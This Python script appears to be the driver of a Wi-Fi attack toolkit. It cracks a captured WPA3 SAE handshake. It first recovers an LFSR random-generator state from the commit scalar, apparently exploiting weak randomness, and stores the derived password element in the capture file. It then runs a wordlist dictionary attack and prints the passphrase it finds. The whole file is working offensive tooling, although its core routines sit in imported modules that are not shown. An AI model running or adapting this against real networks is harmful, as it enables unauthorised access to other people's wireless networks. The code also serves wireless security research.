"""Crack one captures/*_sae.json against a wordlist: search for the LFSR state when the file has
none, store the recovered PWE back into it, then walk the wordlist."""
import argparse
import sys
import time
from pathlib import Path

from wifit3.crack.passwords import read_passwords
from wifit3.crack.sae_recovery import passphrase_matches, sae_target, store_recovered_state
from wifit3.crack.state_search import recover_state
from wifit3.dot11.sae import SaeCommitStatus
from wifit3.dot11.wpa import psk_bytes
from wifit3.persist.sae_capture import read_sae_capture, write_sae_capture


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("capture", help="a captures/*_sae.json file")
    parser.add_argument("wordlist")
    args = parser.parse_args()

    path = Path(args.capture)
    capture = read_sae_capture(path)
    if capture is None:
        sys.exit(f"[-] {path.name} is not a readable SAE capture")
    if capture.method == SaeCommitStatus.HUNT_AND_PECK:
        algorithm = "hunting-and-pecking"
    elif capture.method == SaeCommitStatus.HASH_TO_ELEMENT:
        algorithm = "hash-to-element"
    else:
        algorithm = "hash-to-element with SAE-PK"
    print(f"[*] {capture.ssid} {capture.bssid} {capture.method.name} ({algorithm})")

    if capture.mask is None:
        started = time.monotonic()
        state = recover_state(capture.scalar)
        if state is None or not store_recovered_state(capture, state):
            sys.exit(f"[-] no LFSR state for this commit "
                     f"after {time.monotonic() - started:.1f} s")
        write_sae_capture(capture, path)
        print(f"[+] state 0x{state:08x} in {time.monotonic() - started:.1f} s, "
              f"PWE stored in {path.name}")
    else:
        print(f"[*] state 0x{capture.lfsr_state:08x} already recovered")

    target = sae_target(capture)
    if target is None:
        sys.exit("[-] the capture has no SSID to build a target from")

    started = time.monotonic()
    tried = 0
    for passphrase in read_passwords(Path(args.wordlist)):
        tried += 1
        if passphrase_matches(target, psk_bytes(passphrase)):
            print(f"[+] passphrase: {passphrase}  ({tried} candidates, "
                  f"{time.monotonic() - started:.1f} s)")
            return
    elapsed = time.monotonic() - started
    print(f"[-] not in the wordlist ({tried} candidates, {elapsed:.1f} s, "
          f"{tried / elapsed:.0f}/s)")


if __name__ == "__main__":
    main()
